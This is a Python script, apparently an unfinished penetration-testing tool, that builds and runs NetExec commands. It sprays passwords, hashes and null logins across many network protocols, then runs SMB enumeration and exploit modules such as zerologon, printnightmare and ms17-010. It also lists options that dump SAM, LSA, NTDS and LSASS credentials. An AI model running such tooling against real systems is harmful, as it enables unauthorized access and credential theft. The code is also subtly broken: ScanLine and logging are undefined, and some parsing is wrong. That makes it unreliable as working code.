import ipaddress
import itertools
import os
import shlex
import subprocess
import sys
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from pathlib import Path
from typing import Annotated

import typer
from rich import print
from rich.console import Console
from rich.table import Table


@dataclass
class ValidAuth:
    target: str
    protocol: str
    username: str
    credential: str
    credential_type: str
    pwned: bool
    local_auth: bool


valid_auths: list[ValidAuth] = []
valid_auths_lock = threading.Lock()


@dataclass
class Resolved:
    values: list[str]
    is_file: bool


def input_resolve(arg: str) -> Resolved:
    if not arg:
        return Resolved(values=[], is_file=False)

    p = Path(arg)
    if p.is_file():
        return Resolved(values=p.read_text().splitlines(), is_file=True)

    return Resolved(values=[arg], is_file=False)


def parse_scan_line(line: str) -> ScanLine | None:
    parts = line.split()
    if len(parts) < 5:
        return None
    return ScanLine(
        protocol=parts[0],
        target=parts[1],
        port=parts[2],
        hostname=parts[3],
        status=parts[4],
        message=" ".join(parts[5:]),
    )


def target_validity(targets: list) -> list:
    new_list = []
    for target in targets:
        if ipaddress.IPv4Address(target):
            new_list.append(target)
    return new_list


def password_scans_builder(target, username, password):
    queries = []
    protocols = ["smb", "ldap", "winrm", "mssql", "ssh", "ftp", "rdp", "wmi", "vnc"]
    local = ["smb", "mssql", "wmi"]
    for pro, t, u, p in itertools.product(protocols, target, username, password):
        if pro in local:
            query = f"nxc {pro} {t[0]} -u '{u}' -p '{p}'"
            queries.append(query)
            query = f"nxc {pro} {t[0]} -u '{u}' -p '{p}' --local-auth"
            queries.append(query)
        else:
            query = f"nxc {pro} {t[0]} -u '{u}' -p '{p}'"
            queries.append(query)

    # print(len(queries))
    return queries


def anonscan_builder(target):
    queries = []
    protocols = ["smb", "ldap", "winrm", "mssql", "ssh", "ftp", "rdp", "wmi", "vnc"]
    for protocol in protocols:
        query = f"nxc {protocol} {target[0]} -u '' -p ''"
        queries.append(query)
        query = f"nxc {protocol} {target[0]} -u 'a' -p ''"
        queries.append(query)
    return queries


def hash_scans_builder(target, username, hash):
    queries = []
    protocols = ["smb", "ldap", "winrm", "mssql", "rdp", "wmi"]
    local = ["smb", "mssql", "wmi"]
    for pro, t, u, h in itertools.product(protocols, target, username, hash):
        if pro in local:
            query = f"nxc {pro} {t[0]} -u '{u}' -H '{h}'"
            queries.append(query)
            query = f"nxc {pro} {t[0]} -u '{u}' -H '{h}' --local-auth"
            queries.append(query)
        else:
            query = f"nxc {pro} {t[0]} -u '{u}' -H '{h}'"
            queries.append(query)

    # print(len(queries))
    return queries


def run_single_scan(scan):
    print(scan)
    result = subprocess.run(shlex.split(scan), capture_output=True, text=True)
    # print(result)
    if "[+]" in result.stdout:
        s = shlex.split(scan)
        protocol = s[1]
        target = s[2]
        username = s[4]
        is_hash = "-H" in s
        cred_type = "hash" if is_hash else "password"
        credential = s[s.index("-H" if is_hash else "-p") + 1]
        pwned = True if "Pwn3d" in s[-1] else False
        local_auth = True if "--local-auth" in scan else False

        auth = ValidAuth(
            target, protocol, username, credential, cred_type, pwned, local_auth
        )
        with valid_auths_lock:
            valid_auths.append(auth)

        if username == "":
            print(f"valid NULL auth for {target} ({protocol})")
        else:
            print(
                f"valid auth for {target} ({protocol}): username = {username}, {cred_type} = {credential}"
            )


def run_authentication_check(scans: list):
    with ThreadPoolExecutor(max_workers=10) as executor:
        futures = [executor.submit(run_single_scan, scan) for scan in scans]
    for future in as_completed(futures):
        try:
            future.result()
        except Exception as e:
            logging.error(f"Scan failed: {e}")


def auth_scan(target, username, password, hash):
    password_scans = []
    hash_scans = []
    if len(password) > 0:
        password_scans = password_scans_builder(target, username, password)
    if len(hash) > 0:
        hash_scans = hash_scans_builder(target, username, hash)
    anonscan = anonscan_builder(target)
    scans_to_run = anonscan + password_scans + hash_scans
    run_authentication_check(scans_to_run)


def smb_data_processing(result, scan):
    pass


def smb_enumeration(target, username, cred, cred_type):
    flag = ""
    arguments = [
        "--shares",
        "--users",
        "--rid-brute",
        "-M zerologon",
        "-M nopac",
        "-M printnightmare",
        "-M smbghost",
        "-M ms17-010",
        "-M ntlm_reflection",
        "-M coerce_plus",
        "-M Spider_plus",
    ]
    pwned_arguments = ["--sam", "--lsa", "--ntds", "-M lsassy", "--dpapi"]
    scans = []
    if cred_type == "password":
        flag = "-p"
    else:
        flag = "-H"
    query_template = f"nxc smb {target} -u '{username}' {flag} '{cred}' "
    for args in arguments:
        scans.append(query_template + args)
    for scan in scans:
        print(scan)
        result = subprocess.run(shlex.split(scan), capture_output=True, text=True)
        print(result.stdout)
        smb_data_processing(result, scan)


def enumeration():
    for v in valid_auths:
        print(v)
        match v.protocol:
            case "smb":
                print("smb")
                smb_enumeration(v.target, v.username, v.credential, v.credential_type)
            # case "ldap":
            #     ldap_enumeration(v.target, v.username, v.credential, v.credential_type)
            # case "winrm":
            #     winrm_enumeration(v.target, v.username, v.credential, v.credential_type)
            # case "mssql":
            #     mssql_enumeration(v.target, v.username, v.credential, v.credential_type)
            # case "ssh":
            #     ssh_enumeration(v.target, v.username, v.credential, v.credential_type)
            # case "rdp":
            #     rdp_enumeration(v.target, v.username, v.credential, v.credential_type)
            # case "wmi":
            #     wmi_enumeration(v.target, v.username, v.credential, v.credential_type)
            # case "vnc":
            #     vnc_enumeration(v.target, v.username, v.credential, v.credential_type)


def main(
    target: Annotated[
        str,
        typer.Option(
            "--target", "-t", help="IPv4 address for the target / file with targets"
        ),
    ],
    username: Annotated[
        str, typer.Option("--username", "-u", help="username / file with usernames ")
    ] = "",
    password: Annotated[
        str, typer.Option("--password", "-p", help="password / file with passwords ")
    ] = "",
    hash: Annotated[str, typer.Option("--Hash", "-H", help="hash or hash file ")] = "",
):
    print("[italic red]Hello[/italic red] World!")

    target = target_validity(input_resolve(target).values)
    username = input_resolve(username).values
    password = input_resolve(password).values
    hash = input_resolve(hash).values

    total_combos = len(target) * len(username) * (len(password) or 1) * (len(hash) or 1)

    auth_scan(target, username, password, hash)
    print("got here")
    enumeration()


if __name__ == "__main__":
    typer.run(main)
